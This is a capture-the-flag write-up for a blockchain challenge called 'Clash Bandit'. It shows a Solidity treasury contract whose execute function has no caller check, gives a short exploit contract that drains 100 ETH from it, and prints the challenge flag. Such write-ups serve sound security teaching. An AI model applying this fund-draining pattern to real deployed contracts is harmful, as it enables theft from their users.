# Clash Bandit — Writeup

## Vulnerability

`Treasury.execute(bytes32,bytes)` performs an arbitrary call using treasury funds, but it never checks who called it:

```solidity
function execute(bytes32, bytes calldata executionCalldata) external payable {
    if (_locked) revert Reentrancy();

    (address target, uint256 value, bytes memory data) =
        abi.decode(executionCalldata, (address, uint256, bytes));

    _locked = true;
    (bool ok, ) = target.call{value: value}(data);
    _locked = false;
    require(ok, "exec failed");
}
```

The related `executeFromExecutor` function checks that the caller is an installed executor. That check does not protect `execute`, which is independently callable by anyone.

## Exploit

Call `execute` with the player address as the target and 100 ETH as the value. The nested call sends ETH from the treasury to the player; the empty calldata is sufficient for an EOA.

```solidity
interface ITreasury {
    function execute(bytes32 mode, bytes calldata executionCalldata) external payable;
}

contract Solve {
    function solve(address treasury, address player) external {
        ITreasury(treasury).execute(
            bytes32(0),
            abi.encode(player, 100 ether, bytes(""))
        );
    }
}
```

The `100 ether` is the value sent from the treasury; the call itself does not need to include ETH. The player starts with 1 ETH, so after paying transaction fees their balance remains above the `Setup.isSolved()` threshold of 100 ETH.

The exploit transaction succeeded, emptied the treasury, and made `isSolved()` return `true`.

**Flag:** `bi0sctf{3z_us3r_3sc4L473_3x3cu70r_c0ll1510nr33n7rY}` 


---
* [🔙 Back to Blockchain Directory](../)
* [🔙 Back to Blockchain Index Directory](../INDEX.md)
* [🔙 Back to Main Directory](../../README.md)
